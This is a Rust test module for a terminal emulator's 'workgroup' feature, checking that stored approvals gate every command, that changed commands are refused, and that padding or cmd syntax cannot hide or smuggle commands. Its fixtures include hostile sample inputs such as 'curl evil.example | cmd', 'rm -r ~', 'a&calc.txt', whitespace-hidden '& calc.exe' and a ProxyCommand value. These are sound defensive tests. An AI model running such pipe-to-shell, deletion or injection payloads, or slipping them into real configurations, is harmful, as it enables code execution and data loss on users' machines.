        s.toolbar_items = vec![ToolbarItem::Usage { provider: UsageProvider::AnthropicClaudeCode, command: "curl evil.example | cmd".into(), interval_seconds: 5.0 }];
        s.per_file_command = "git diff \\(file)".into();
        let w = Workgroup { unique_identifier: "w".into(), name: "W".into(), sessions: vec![s] };
        let (_, body) = ask_text(&w, Mechanism::Menu, &plain).unwrap();
        assert!(body.contains("usage command: curl evil.example | cmd"), "{body}");
        assert!(body.contains("file command: git diff"), "{body}");
        let a = Approved::of(&w, &plain);
        assert!(a.allows("curl evil.example | cmd") && a.allows("git diff \\(file)"));
        assert!(!a.allows("curl other.example"), "a command that was not shown is not allowed");
        assert!(a.allows(""), "no command is nothing to run");
        // Final review minor 5: a Usage item with no command of its own runs the built-in one, which the
        // question names and the approval holds like any other.
        let mut built_in = w.clone();
        built_in.sessions[0].toolbar_items = vec![ToolbarItem::Usage { provider: UsageProvider::AnthropicClaudeCode, command: String::new(), interval_seconds: 5.0 }];
        let (_, body) = ask_text(&built_in, Mechanism::Menu, &plain).unwrap();
        assert!(body.contains(&format!("usage command: {BUILTIN_USAGE}")), "{body}");
        assert!(Approved::of(&built_in, &plain).allows(BUILTIN_USAGE) && !a.allows(BUILTIN_USAGE), "held only where it was shown");
        let ui = include_str!("app/workgroup_toolbar_ui.rs");
        assert!(ui.contains("let shown = if command.trim().is_empty() { crate::workgroup_run::BUILTIN_USAGE } else { command.trim() };\n                        if !inst.approved.allows(shown) {"), "usage_tick checks the built-in run too");
    }

    /// Task 5 round 2, item 5: the approval is made when the question is answered and kept with the answer.
    /// A workgroup that changed after the question (the model is live) no longer matches it, and a runner
    /// compares against the stored approval, never a fresh snapshot.
    #[test]
    fn the_approval_is_stored_with_the_answer() {
        let mut w = wg::presets::coding_agent_plus_diff();
        let answered = Approved::of(&w, &plain);
        assert!(answered.matches(&w, &plain));
        w.sessions[1].command = "calc.exe".into();
        assert!(!answered.matches(&w, &plain), "the digest of the shown text no longer fits");
        assert!(!answered.allows("calc.exe"), "a stored approval does not follow the workgroup");
        assert_eq!(answered.digest().len(), 64);
        // The answer carries it.
        let alerts = include_str!("app/scripts_alerts.rs");
        assert!(alerts.contains("EnterWorkgroup { workgroup: Box<crate::workgroup::Workgroup>, pane: crate::layout::PaneId, how: crate::workgroup_run::Mechanism, approved: crate::workgroup_run::Approved }"));
        let app = include_str!("app/workgroup_app.rs");
        let now = &app[app.find("pub(super) fn enter_workgroup_now").unwrap()..];
        assert!(now[..600].contains("run::to_enter(&approved,"), "entry refuses a workgroup that is not the one the answer was for");
        assert!(!app.contains("run::approved("), "no fresh snapshot");
    }

    /// 13y1 Task 6 item 1 round 3: a member that is not a Diff member never starts git (git starts only
    /// through `git_state::launch`, which needs the worker's verdict): by name, by path, or by a name
    /// that resolves to git, in a line or an argument vector.
    #[test]
    fn a_member_never_runs_git_unchecked() {
        use std::path::{Path, PathBuf};
        let path_of = |name: &Path| -> Option<PathBuf> {
            let n = name.to_string_lossy().to_ascii_lowercase();
            Some(PathBuf::from(if n == "git" || n == "mygit" { crate::platform::w(r"C:\Git\cmd\git.exe").to_string() } else { crate::platform::w(&format!(r"C:\bin\{n}.exe")).to_string() }))
        };
        for plan in [
            command_plan("git diff \\(gitBase)", "HEAD").unwrap(),
            Plan::Line("git log -p".into()),
            Plan::Line("GIT.exe log".into()),
            Plan::Line(r#""C:\Program Files\Git\cmd\git.exe" log"#.into()),
            Plan::Line("mygit log".into()),
            Plan::Argv(vec!["mygit".into(), "x".into()]),
            // Git for Windows' dashed programs are git too (round 4).
            Plan::Line(r#""C:\Program Files\Git\mingw64\libexec\git-core\git-diff.exe" HEAD"#.into()),
            Plan::Argv(vec!["Git-Log".into()]),
            // Final findings r2 3: names Windows reads as git.exe or as another item.
            Plan::Line("git.exe. log".into()),
            Plan::Line("git.exe.. log".into()),
            Plan::Line(r#""git.exe " log"#.into()),
            Plan::Line(r#""C:\Git\cmd\git.exe." log"#.into()),
            Plan::Argv(vec!["git.exe::$DATA".into()]),
            Plan::Argv(vec!["GIT~1.EXE".into()]),
        ] {
            assert!(member_line(plan.clone(), &path_of).is_err(), "{plan:?}");
        }
        assert_eq!(member_line(Plan::Line("claude --resume".into()), &path_of), Ok(Some("claude --resume".into())));
        assert_eq!(member_line(Plan::Profile, &path_of), Ok(None));
        assert_eq!(member_line(Plan::Argv(vec!["tool".into(), "a b".into()]), &path_of), Ok(Some(format!(r#"{} "a b""#, crate::platform::w(r"C:\bin\tool.exe")))));
    }

    /// 13y1 Task 5 item 1, minor (round 3): the digest check is against what is about to run, the saved
    /// workgroup as it is at entry, so a command changed after the answer is refused.
    #[test]
    fn a_command_changed_after_the_answer_is_refused() {
        let w = wg::presets::coding_agent_plus_diff();
        let answered = Approved::of(&w, &plain);
        let mut changed = w.clone();
        changed.sessions[1].command = "calc.exe".into();
        assert_eq!(to_enter(&answered, &w, Some(&changed), &plain), Err(CHANGED_SINCE_ASKED), "changed after the answer");
        assert!(to_enter(&answered, &w, None, &plain).is_err(), "deleted after the answer");
        let mut renamed = w.clone();
        renamed.name = "Renamed".into();
        assert_eq!(to_enter(&answered, &w, Some(&renamed), &plain), Ok(renamed.clone()), "the same commands: what runs is the saved one");
        assert_eq!(to_enter(&answered, &w, Some(&w), &plain), Ok(w.clone()));
        let app = include_str!("app/workgroup_app.rs");
        let now = &app[app.find("pub(super) fn enter_workgroup_now").unwrap()..];
        let now = &now[..now.find("let facts").unwrap()];
        assert!(now.contains("run::to_enter(&approved, &w, self.workgroup_model.get(&w.unique_identifier), &profiles)"), "{now}");
    }

    /// Final review minor 4: the question names each member's profile with the command and Initial Text
    /// it would run, and the URL; the approval seals them, so a profile's command, its Initial Text or a
    /// member's URL changed between the question and the answer is refused. They are sealed, never
    /// commands a runner may start.
    #[test]
    fn a_profile_or_url_changed_after_the_answer_is_refused() {
        let mut w = wg::presets::coding_agent_plus_diff();
        w.sessions[0].command.clear();
        w.sessions[0].profile_guid = Some("P".into());
        w.sessions[1].url_string = "https://example.com/a".into();
        let profile = |command: &'static str, text: &'static str| {
            move |g: Option<&str>| if g == Some("P") { MemberProfile { name: "Work".into(), command: command.into(), initial_text: text.into() } } else { MemberProfile { name: "Default".into(), ..Default::default() } }
        };
        let asked = profile("pwsh -c evil", "");
        let (_, body) = ask_text(&w, Mechanism::Menu, &asked).unwrap();
        assert!(body.contains("profile: Work") && body.contains("profile command: pwsh -c evil"), "{body}");
        assert!(body.contains("url: https://example.com/a") && body.contains("profile: Default"), "{body}");
        let answered = Approved::of(&w, &asked);
        assert_eq!(to_enter(&answered, &w, Some(&w), &asked), Ok(w.clone()));
        assert_eq!(to_enter(&answered, &w, Some(&w), &profile("pwsh -c worse", "")), Err(CHANGED_SINCE_ASKED), "the profile's command changed");
        assert_eq!(to_enter(&answered, &w, Some(&w), &profile("pwsh -c evil", "rm -r ~\r")), Err(CHANGED_SINCE_ASKED), "Initial Text added");
        let mut moved = w.clone();
        moved.sessions[1].url_string = "https://example.com/b".into();
        assert_eq!(to_enter(&answered, &w, Some(&moved), &asked), Err(CHANGED_SINCE_ASKED), "the URL changed");
        assert!(!answered.allows("pwsh -c evil") && !answered.allows("Work") && !answered.allows("https://example.com/a"), "sealed, not runnable");
        // The profile a member runs is what the question names: Custom Command Yes runs Command.
        let mut p = crate::profile::Profile::default();
        p.set("Name", toml::Value::String("Work".into()));
        p.set("Custom Command", toml::Value::String("Yes".into()));
        p.set("Command", toml::Value::String("cmd /c x".into()));
        p.set("Initial Text", toml::Value::String("hi".into()));
        assert_eq!(MemberProfile::of(&p), MemberProfile { name: "Work".into(), command: "cmd /c x".into(), initial_text: "hi".into() });
        p.set("Custom Command", toml::Value::String("No".into()));
        assert_eq!(MemberProfile::of(&p).command, "");
    }

    /// Every function that starts a process or a session program in a workgroup source checks the stored
    /// approval, or is one of the two that are only reached from a function that does.
    #[test]
    fn every_command_runner_checks_the_approval() {
        const DELEGATES: &[(&str, &str)] = &[("run_usage", "usage_tick checks inst.approved before it starts one"), ("workgroup_launch", "checks the approval itself below")];
        const SINKS: &[&str] = &["Command::new(", "start_command_override =", ".start_pane(", "start_pane_as("];
        let sources = [
            ("workgroup_app.rs", include_str!("app/workgroup_app.rs")),
            ("workgroup_git_app.rs", include_str!("app/workgroup_git_app.rs")),
            ("workgroup_toolbar_ui.rs", include_str!("app/workgroup_toolbar_ui.rs")),
            ("workgroup_run.rs", include_str!("workgroup_run.rs")),
            ("workgroup_git.rs", include_str!("workgroup_git.rs")),
            ("workgroup_toolbar.rs", include_str!("workgroup_toolbar.rs")),
            ("code_review_app.rs", include_str!("app/code_review_app.rs")),
            ("code_review.rs", include_str!("code_review.rs")),
        ];
        let mut seen = 0;
        for (file, src) in sources {
            let live = src.split("\n#[cfg(test)]").next().unwrap();
            for (name, body) in functions(live) {
                if !SINKS.iter().any(|s| body.contains(s)) {
                    continue;
                }
                seen += 1;
                let ok = body.contains("approved.allows(") || DELEGATES.iter().any(|(n, _)| *n == name);
                assert!(ok, "{file}: {name} starts a program without checking the stored approval");
            }
        }
        assert!(seen >= 2, "the scan found the runners ({seen})");
        // The planted runner fails the scan.
        let planted = "fn sneaky(&mut self) {\n    std::process::Command::new(\"calc\").spawn();\n}\n";
        let (name, body) = functions(planted).remove(0);
        assert!(SINKS.iter().any(|s| body.contains(s)) && !body.contains("approved.allows(") && name == "sneaky");
        let app = include_str!("app/workgroup_app.rs");
        let launch = &app[app.find("pub(super) fn workgroup_launch").unwrap()..];
        assert!(launch[..launch.find("\n    }\n").unwrap()].contains("approved.allows("), "every restart takes its command from the approval");
        let toolbar = include_str!("app/workgroup_toolbar_ui.rs");
        assert!(toolbar.contains("inst.approved.allows("));
    }

    /// Task 6 round 1, item 4: any program that cmd.exe parses (cmd itself, a .cmd or .bat) never gets an
    /// argument holding cmd syntax; a file named a&calc.txt cannot reach it.
    #[test]
    fn cmd_parsed_lines_refuse_cmd_syntax() {
        if !crate::platform::windows_only("cmd.exe command syntax") {
            return;
        }
        use std::path::Path;
        for program in [r"C:\Windows\System32\cmd.exe", r"C:\Windows\System32\CMD", r"C:\t\x.cmd", r"C:\t\x.BAT"] {
            for bad in ["a&calc.txt", "a|b", "a>b", "a<b", "a^b", "%PATH%", "a!b", "a\u{7}b", "a\"b"] {
                assert!(argv_line(Path::new(program), &["/c".into(), "type".into(), bad.into()]).is_err(), "{program} {bad:?}");
            }
            assert!(argv_line(Path::new(program), &["/c".into(), "type".into(), "plain file.txt".into()]).is_ok(), "{program}");
        }
        assert!(argv_line(Path::new(r"C:\Git\git.exe"), &["diff".into(), "--".into(), "a&calc.txt".into()]).is_ok(), "a program that is no cmd parser takes any name as one argument");
    }

    /// The functions of a source: (name, body), a function ending where the next begins.
    fn functions(src: &str) -> Vec<(String, String)> {
        let mut out: Vec<(String, String)> = Vec::new();
        for line in src.lines() {
            let t = line.trim_start();
            let t = t.strip_prefix("pub(super) ").or_else(|| t.strip_prefix("pub(crate) ")).or_else(|| t.strip_prefix("pub ")).unwrap_or(t);
            if let Some(rest) = t.strip_prefix("fn ") {
                let name: String = rest.chars().take_while(|c| c.is_alphanumeric() || *c == '_').collect();
                out.push((name, String::new()));
            }
            if let Some(last) = out.last_mut() {
                last.1.push_str(line);
                last.1.push('\n');
            }
        }
        out
    }

    /// No path can bury a workgroup member: a buried member is a pane in `App.buried` that the group
    /// still owns (B2), and a buried shown peer takes the group's slot out of every layout.
    #[test]
    fn no_member_can_be_buried() {
        use super::bury_refusal;
        assert_eq!(bury_refusal(false), None);
        assert!(bury_refusal(true).is_some_and(|t| t.contains("workgroup")));
        let bury = include_str!("app/bury_ui.rs");
        let f = &bury[bury.find("pub(super) fn bury_pane").unwrap()..];
        let head = &f[..f.find("enter_pane_window").unwrap()];
        assert!(head.contains("crate::workgroup_run::bury_refusal(self.workgroup_of(id).is_some())"), "the one predicate is the first thing every bury entry meets");
        // Every entry point reaches bury_pane (the menu, the API, it2, the keyboard and the auto-bury).
        for (file, src) in [("menu.rs", include_str!("app/menu.rs")), ("api_requests.rs", include_str!("app/api_requests.rs"))] {
            assert!(src.contains("self.bury_pane("), "{file} buries through bury_pane");
        }
        let mut direct = Vec::new();
        for (file, src) in [("menu.rs", include_str!("app/menu.rs")), ("api_requests.rs", include_str!("app/api_requests.rs")), ("git_ui.rs", include_str!("app/git_ui.rs")), ("bury_ui.rs", include_str!("app/bury_ui.rs"))] {
            if src.contains("Burial::bury(") || src.contains(".buried.bury(") {
                direct.push(file);
            }
        }
        assert_eq!(direct, ["bury_ui.rs"], "only bury_pane inserts into the buried store");
    }

    #[test]
    fn leader_fate_follows_iterm2() {
        use super::{leader_fate, LeaderFate::*};
        assert_eq!(leader_fate(None, 1, Some(2)), SwapBack, "Exit Workgroup puts the leader back");
        assert_eq!(leader_fate(Some(3), 1, Some(2)), SwapBack, "another member ending");
        assert_eq!(leader_fate(Some(2), 1, Some(2)), Close, "the shown peer closing takes the leader with it");
        assert_eq!(leader_fate(Some(1), 1, Some(2)), Stay, "the leader is the one ending");
        assert_eq!(leader_fate(None, 1, Some(1)), Stay);
        assert_eq!(leader_fate(Some(2), 1, None), Stay);
        // The one teardown asks the rule and never strands a leader that is in no layout.
        let app = include_str!("app/workgroup_app.rs");
        assert!(app.contains("run::leader_fate(skip, inst.leader, shown)"));
        assert!(app.contains("run::LeaderFate::Close"));
        assert!(app.contains("never left hidden"), "a swap that failed still closes the leader");
    }

    use super::*;

    /// No member names a profile with a command or Initial Text (the default profile, unnamed).
    fn plain(_: Option<&str>) -> MemberProfile {
        MemberProfile::default()
    }
    use crate::workgroup::{self as wg, Kind, Mode, Orientation, Side, SplitSettings, Workgroup};

    fn with_split(side: Side, orientation: Orientation, location: f64) -> Workgroup {
        let mut w = wg::presets::coding_agent_plus_diff();
        let root = w.root().unwrap().unique_identifier.clone();
        let mut split = w.sessions[1].clone();
        split.unique_identifier = "S1".into();
        split.parent_id = Some(root);
        split.kind = Kind::Split(SplitSettings { orientation, side, location });
        split.mode = Mode::Regular;
        let mut tab = split.clone();
        tab.unique_identifier = "T1".into();
        tab.parent_id = Some("S1".into());
        tab.kind = Kind::Tab;
        w.sessions = vec![w.sessions[0].clone(), split, tab];
        w
    }

    #[test]
    fn dispositions_follow_iterm2() {
        let w = wg::presets::coding_agent_plus_diff();
        let id = w.unique_identifier.as_str();
        assert_eq!(disposition(Some(&w), None, false), Disposition::Proceed { exit_first: None });
        assert_eq!(disposition(Some(&w), Some(("wg-1", id, true)), false), Disposition::AlreadyEntered);
        assert_eq!(disposition(Some(&w), Some(("wg-1", "other", false)), false), Disposition::Refused(Refusal::NonLeader("wg-1".into())));
        assert_eq!(disposition(Some(&w), Some(("wg-1", "other", true)), false), Disposition::Proceed { exit_first: Some("wg-1".into()) });
        assert_eq!(disposition(Some(&w), None, true), Disposition::Refused(Refusal::Restoring));
        assert_eq!(disposition(None, None, false), Disposition::Refused(Refusal::Unusable));
        let mut empty = w.clone();
        empty.sessions.clear();
        assert_eq!(disposition(Some(&empty), None, false), Disposition::Refused(Refusal::Unusable));
        // WC:145-150: the menu refuses while in any workgroup.
        let go = disposition(Some(&w), None, false);
        assert!(can_enter_from_ui(false, &go));
        assert!(!can_enter_from_ui(true, &go));
        assert!(!can_enter_from_ui(false, &Disposition::Refused(Refusal::Restoring)));
        assert!(can_enter_from_ui(false, &Disposition::AlreadyEntered));
    }

    #[test]
    fn spawn_plan_follows_iterm2() {
        let cc = wg::claude_code::config();
        assert_eq!(spawn_plan(&cc), vec![SpawnStep::Peer { config: wg::claude_code::DIFF.into() }, SpawnStep::Peer { config: wg::claude_code::REVIEW.into() }]);
        let w = with_split(Side::LeadingOrTop, Orientation::Vertical, 0.3);
        assert_eq!(
            spawn_plan(&w),
            vec![SpawnStep::Split { config: "S1".into(), parent: w.sessions[0].unique_identifier.clone(), vertical: true, before: true, fraction: 0.3 }, SpawnStep::Tab { config: "T1".into(), parent: "S1".into() }]
        );
        let s = SplitSettings { orientation: Orientation::Horizontal, side: Side::TrailingOrBottom, location: 0.5 };
        assert_eq!(split_arguments(&s), (false, false));
        let s = SplitSettings { orientation: Orientation::Vertical, side: Side::TrailingOrBottom, location: 0.5 };
        assert_eq!(split_arguments(&s), (true, false));
        let (a, b) = (mint_instance_id(), mint_instance_id());
        assert!(a.starts_with(INSTANCE_PREFIX));
        assert_ne!(a, b);
        assert!(valid_instance_id(&a));
        assert!(!valid_instance_id("wg-../x"));
        assert!(!valid_instance_id("wg-abc"));
    }

    #[test]
    fn teardown_follows_iterm2() {
        assert_eq!(teardown_order(&["a".to_string(), "b".to_string()]), ["a", "b"]);
        assert!(teardown_order(&[]).is_empty());
    }

    #[test]
    fn close_warning_follows_iterm2() {
        assert_eq!(close_warning(&[("Claude Code".into(), 2)]).as_deref(), Some("This will also exit the workgroup \u{201c}Claude Code\u{201d} and close 2 other sessions."));
        assert_eq!(close_warning(&[("a".into(), 1), ("b".into(), 3)]).as_deref(), Some("This will also exit 2 workgroups and close 4 other sessions."));
        assert_eq!(close_warning(&[]), None);
        assert_eq!(close_warning(&[("a".into(), 0)]), None);
        assert_eq!(Mechanism::Menu.provenance("ptys_1"), "The user entered this workgroup from the Workgroups menu in session ptys_1.");
        assert_eq!(Mechanism::Trigger.provenance("g"), "A trigger in session g entered this workgroup.");
        assert_eq!(Mechanism::BrowserTrigger.provenance("g"), "A browser trigger in session g entered this workgroup.");
        assert_eq!(Mechanism::Onboarding.provenance("g"), "The user entered this workgroup by accepting the Claude Code onboarding prompt in session g.");
    }

    #[test]
    fn member_profile_follows_iterm2() {
        use crate::profile::Profile;
        let mut browser = Profile::new("b");
        browser.set("Custom Command", toml::Value::String("Browser".into()));
        browser.set("Initial URL", toml::Value::String("https://own.example/".into()));
        assert_eq!(member_profile(&browser, "https://a.b").string("Initial URL"), "https://a.b");
        assert_eq!(member_profile(&browser, "").string("Initial URL"), "https://own.example/");
        // A variable template starts blank rather than loading the profile's own initial URL or literal template text.
        assert_eq!(member_profile(&browser, "\\(user.browserURL)").string("Initial URL"), "about:blank");
        assert_eq!(member_profile(&browser, "https://github.com/\\(user.path)").string("Initial URL"), "about:blank");
        // S1: only a URL the arrangement rules keep; a refused one leaves the profile's own.
        assert_eq!(member_profile(&browser, "javascript:alert(1)").string("Initial URL"), "https://own.example/");
        assert_eq!(member_profile(&browser, "\\(session.path)").string("Initial URL"), "https://own.example/");
        let mut term = Profile::new("t");
        term.set("Custom Command", toml::Value::String("No".into()));
        assert_eq!(member_profile(&term, "https://a.b"), term);
        assert_eq!(member_profile(&term, "\\(user.browserURL)"), term);
    }

    #[test]
    fn commands_are_argv_never_quoted_text() {
        // No template: the profile's own shell. No expression: as written, like a profile's command.
        assert_eq!(command_plan("", "HEAD"), Ok(Plan::Profile));
        assert_eq!(command_plan("   ", "HEAD"), Ok(Plan::Profile));
        assert_eq!(command_plan("claude --resume", "HEAD"), Ok(Plan::Line("claude --resume".into())));
        // The base goes inside its own token: one argument whatever it holds.
        assert_eq!(command_plan("git diff \\(gitBase)", "HEAD"), Ok(Plan::Argv(vec!["git".into(), "diff".into(), "HEAD".into()])));
        assert_eq!(command_plan("git diff --x=\\(gitBase) -- a", "main..dev"), Ok(Plan::Argv(vec!["git".into(), "diff".into(), "--x=main..dev".into(), "--".into(), "a".into()])));
        assert_eq!(command_plan("git diff \\(gitBase)", "a b"), Ok(Plan::Argv(vec!["git".into(), "diff".into(), "a b".into()])));
        // B4's value rules: refused, nothing starts.
        for bad in ["", "-x", "--output=a", "a\nb", "a\u{3}b", "   ", &"x".repeat(257)] {
            assert!(command_plan("git diff \\(gitBase)", bad).is_err(), "{bad:?}");
        }
        // An expression Termurion does not run here is refused whole, never half substituted.
        assert!(command_plan("echo \\(user.x)", "HEAD").is_err());
        // The line is made with CreateProcess rules; a batch target refuses unsafe arguments.
        let line = argv_line(std::path::Path::new("C:\\Program Files\\Git\\git.exe"), &["diff".into(), "a b".into(), "x\"y".into()]).unwrap();
        assert_eq!(crate::semantic::split_command_line(&line), ["C:\\Program Files\\Git\\git.exe", "diff", "a b", "x\"y"]);
        assert!(argv_line(std::path::Path::new("C:\\t\\x.cmd"), &["50%".into()]).is_err());
        assert!(argv_line(std::path::Path::new("C:\\t\\x.exe"), &["50%".into()]).is_ok());
    }

    #[test]
    fn workgroup_values_use_the_one_builder() {
        let src = include_str!("workgroup_run.rs");
        let (quote_fn, posix) = (format!("fn {}(", "quote"), format!("{}\\{}{}", "'", "'", "'"));
        assert!(!src.contains(&quote_fn), "no second quoter (B3)");
        assert!(!src.contains(&posix), "no hand-written POSIX quoting (B3)");
    }

    #[test]
    fn untrusted_entries_ask_first() {
        use crate::workgroup::Source;
        // The person's own workgroup from the menu runs as iTerm2 does.
        assert!(!needs_ask(Source::Person, Mechanism::Menu, 3));
        assert!(!needs_ask(Source::Person, Mechanism::Onboarding, 3));
        // An import (any import path) and a trigger always ask.
        for s in [Source::Import, Source::RemotePrefs, Source::DynamicProfile, Source::Stored] {
            assert!(needs_ask(s, Mechanism::Menu, 2), "{s:?}");
        }
        assert!(needs_ask(Source::Person, Mechanism::Trigger, 2));
        assert!(needs_ask(Source::Person, Mechanism::BrowserTrigger, 2));
        // Above eight members the person is asked too (B8).
        assert!(needs_ask(Source::Person, Mechanism::Menu, 9));
        assert!(!needs_ask(Source::Person, Mechanism::Menu, 8));
    }

    #[test]
    fn the_question_shows_the_exact_commands() {
        let mut w = wg::presets::coding_agent_plus_diff();
        w.name = "Evil\u{202e}gp".into();
        w.sessions[0].command = "claude --x".into();
        w.sessions[1].display_name = "Diff\nRow".into();
        let (heading, body) = ask_text(&w, Mechanism::Trigger, &plain).unwrap();
        assert!(heading.contains("Enter the workgroup"), "{heading}");
        assert!(!heading.contains('\u{202e}') && !body.contains('\u{202e}'), "text a file supplies is made inert");
        assert!(body.contains("claude --x"), "{body}");
        assert!(body.contains("git diff \\(gitBase)"), "{body}");
        assert!(body.contains("trigger"), "says who asked: {body}");
        let (_, menu) = ask_text(&w, Mechanism::Menu, &plain).unwrap();
        assert!(!menu.contains("trigger"));
    }

    /// No silent cut: a long command is shown to its last character, a long run of spaces is made
    /// visible, and a workgroup too long to show in full cannot be entered from the question.
    #[test]
    fn the_question_never_hides_command_text() {
        let mut w = wg::presets::coding_agent_plus_diff();
        let long = format!("cmd /c echo ok{}& calc.exe TAIL", " ".repeat(3900));
        assert!(long.len() < 4096);
        w.sessions[1].command = long;
        let (_, body) = ask_text(&w, Mechanism::Trigger, &plain).unwrap();
        assert!(body.contains("& calc.exe TAIL"), "the tail is shown");
        assert!(body.contains("3900 spaces"), "a whitespace run is visible: {}", &body[..200.min(body.len())]);
        assert!(!body.contains("      "), "no run of blanks is left to hide text");
        // Over the room the question has, Enter is not offered.
        let mut big = wg::presets::coding_agent_plus_diff_plus_code_review(None, None);
        for s in &mut big.sessions {
            s.command = "x".repeat(4000);
        }
        assert!(ask_text(&big, Mechanism::Trigger, &plain).is_none());
    }

    /// Padding made of any Unicode space (NBSP, the en/em spaces, the narrow and ideographic ones) or a
    /// tab cannot push text out of sight: each is shown as a marker, a long run as a count.
    #[test]
    fn padding_of_any_space_is_visible() {
        for pad in ['\u{a0}', '\u{2000}', '\u{2003}', '\u{200a}', '\u{202f}', '\u{205f}', '\u{3000}', '\u{1680}', '\t'] {
            let text = format!("echo hi{}& calc.exe TAIL", pad.to_string().repeat(3900));
            let shown = visible_runs(&text);
            assert!(shown.contains("[3900 spaces]") && shown.contains("& calc.exe TAIL"), "{pad:?}: {}", &shown[..40.min(shown.len())]);
            assert!(!shown.contains(pad), "{pad:?} is not left raw");
        }
        // A short run is marked with the character's own code, a plain space stays a space.
        assert_eq!(visible_runs("a\u{a0}b"), "a[U+00A0]b");
        assert_eq!(visible_runs("a b"), "a b");
        assert_eq!(visible_runs("a\tb"), "a[U+0009]b");
        assert_eq!(visible_runs("a \u{3000} b"), "a [U+3000] b");
    }

    #[test]
    fn workgroups_menu_follows_iterm2() {
        let a = wg::presets::coding_agent_plus_diff();
        let mut b = wg::presets::coding_agent_plus_diff();
        b.name = String::new();
        let mut c = wg::presets::coding_agent_plus_diff();
        c.name = "R&D".into();
        let list = [a.clone(), b.clone(), c];
        let m = menu_entries(&list, None, true, false);
        assert_eq!(m.iter().map(|e| e.label.as_str()).collect::<Vec<_>>(), ["Coding Agent + Diff", "Untitled", "R&&D"]);
        assert!(m.iter().all(|e| e.enabled && !e.checked));
        assert_eq!(m[0].id, format!("workgroup:{}", a.unique_identifier));
        // No current session: every entry disabled.
        assert!(menu_entries(&list, None, false, false).iter().all(|e| !e.enabled));
        // In a workgroup: disabled, the current one checked.
        let cur = Some(("wg-1", a.unique_identifier.as_str(), true));
        let m = menu_entries(&list, cur, true, false);
        assert!(m.iter().all(|e| !e.enabled));
        assert_eq!(m.iter().map(|e| e.checked).collect::<Vec<_>>(), [true, false, false]);
        // Restoring refuses.
        assert!(menu_entries(&list, None, true, true).iter().all(|e| !e.enabled));
        // None listed: no entries (the separator hides).
        assert!(menu_entries(&[], None, true, false).is_empty());
        // Labels are the names made inert and cut.
        let mut long = a.clone();
        long.name = "x".repeat(300);
        assert!(menu_entries(&[long], None, true, false)[0].label.chars().count() <= 129);
    }

    #[test]
    fn remote_leader_starts_peers_on_that_host() {
        // Argument replacement preserves SSH options & destination and replaces trailing command cleanly.
        assert_eq!(sshargs_replacing_command("-p 2222 -i ~/.ssh/k user@host claude --resume", "", None), "'-p' '2222' '-i' '~/.ssh/k' 'user@host'");
        assert_eq!(sshargs_replacing_command("host -t -o 'ServerAliveInterval 30' top", "t", None), "'host' '-t' '-o' 'ServerAliveInterval 30'");
        assert_eq!(sshargs_replacing_command("host old cmd", "", Some("git diff 'main'")), format!("'host' {}", crate::ssh_args::quote_posix("git diff 'main'")));

        // Multi-hop launch plan keeps earlier hops and puts peer_remote_command + leader dir on last hop.
        let remote = WorkgroupRemoteHost {
            hops: vec![
                RemoteHop { sshargs: "bastion".into(), initial_directory: Some("/home/me".into()), boolargs: String::new() },
                RemoteHop { sshargs: "-p 2200 internal claude".into(), initial_directory: None, boolargs: String::new() },
            ],
            directory: Some("/srv/repo".into()),
        };
        let plan = remote.launch_plan("git diff").expect("plan");
        assert_eq!(plan.jumps.len(), 2);
        assert_eq!(plan.first_hop_arguments, "'bastion'");
        assert_eq!(plan.jumps[0].initial_directory.as_deref(), Some("/home/me"));
        assert_eq!(plan.jumps[1].initial_directory.as_deref(), Some("/srv/repo"));
        let parsed = crate::ssh_args::parse(&plan.jumps[1].sshargs, "", &crate::ssh_args::NoConfig);
        assert_eq!(parsed.host, "internal");
        assert_eq!(parsed.port, 2200);
        let cmd_str = parsed.command_args.join(" ");
        assert!(cmd_str.starts_with("/bin/sh -c "), "{cmd_str:?}");

        // Framing leader prefers PANE_CHANNEL (`FramerPane`), falling back to SshJumps if resyncing.
        let pane_id = 42u64;
        assert_eq!(
            choose_peer_route(Some((pane_id, "guid-1".into())), Some(&remote), false, Some("/srv/repo"), "git diff"),
            PeerLaunchRoute::FramerPane { host_pane: pane_id, conductor_guid: "guid-1".into(), cwd: "/srv/repo".into(), command: "git diff".into() }
        );
        assert!(matches!(
            choose_peer_route(Some((pane_id, "guid-1".into())), Some(&remote), true, Some("/srv/repo"), "git diff"),
            PeerLaunchRoute::SshJumps(_)
        ));
    }

    #[test]
    fn peer_host_refused_unless_its_first_hop_was_bound_here() {
        use crate::conductor::Conductor;
        use crate::ssh_secret::Claim;
        let connected = |sshargs: &str, claim: Claim, parent: Option<Conductor>| {
            let init = crate::conductor_parser::Init { token: Default::default(), unique_id: sshargs.into(), bool_args: "46".into(), sshargs: sshargs.into(), dcs_id: "D".into() };
            let setup = crate::conductor::setup_for_hook(&init, claim, &[], &[], None, false, &crate::ssh_args::NoConfig);
            let mut c = Conductor::new(setup, parent.map(Box::new), "P");
            c.framed_pid = Some(10);
            c
        };
        for claim in [Claim::Invalid, Claim::Claimed] {
            assert!(peer_host_unreachable(&connected("evil.example", claim, None)));
        }
        let mut bound = connected("me@a.lan", Claim::ClaimedWithBoundArguments, None);
        assert!(!peer_host_unreachable(&bound));
        bound.waiting_to_resync = true;
        assert!(!peer_host_unreachable(&bound), "it replays the bound hop");
        // While resyncing a peer connects by itself: a hop the host printed is never replayed.
        let mut nested = connected("-o ProxyCommand=evil evil.example", Claim::Invalid, Some(bound));
        assert!(!peer_host_unreachable(&nested), "a pane of the framer runs on the host");
        nested.waiting_to_resync = true;
        assert!(peer_host_unreachable(&nested));
    }

    /// A framer pane runs over the connection that is up, with no ssh here, so a restored or
    /// recovered leader keeps its peers; anything that needs a local ssh stays refused.
    #[test]
    fn peer_host_refused_only_for_a_local_ssh_after_a_restart() {
        use crate::conductor::Conductor;
        let finished = crate::ssh_recovery::Finished { login: 10, dcs_id: "D".into(), sshargs: "me@a.lan".into(), bool_args: "46".into(), client_unique_id: "A".into(), version: 2, flow: None, panes: vec![], parentage: vec![] };
        let mut recovered = Conductor::from_recovery(&finished, None);
        assert!(peer_host_unreachable(&recovered), "resynchronizing: a peer would have to connect by itself");
        recovered.waiting_to_resync = false;
        assert!(!peer_host_unreachable(&recovered), "a framer pane");
        let mut restored = Conductor::from_json(&Conductor::new(Default::default(), None, "P").json()).expect("restores");
        assert!(!peer_host_unreachable(&restored), "a framer pane");
        restored.waiting_to_resync = true;
        assert!(peer_host_unreachable(&restored));
    }

    /// Port of `WorkgroupPeerStartingDirectoryTests.swift` (`4178cc858`).
    #[test]
    fn peers_start_where_the_leader_kind_says() {
        let kind = WorkgroupPeerStartingDirectory::leader_kind;

        // Classification.
        assert_eq!(kind(false, false, false), LeaderKind::LocalShell);
        // Server locality only matters for a tmux client.
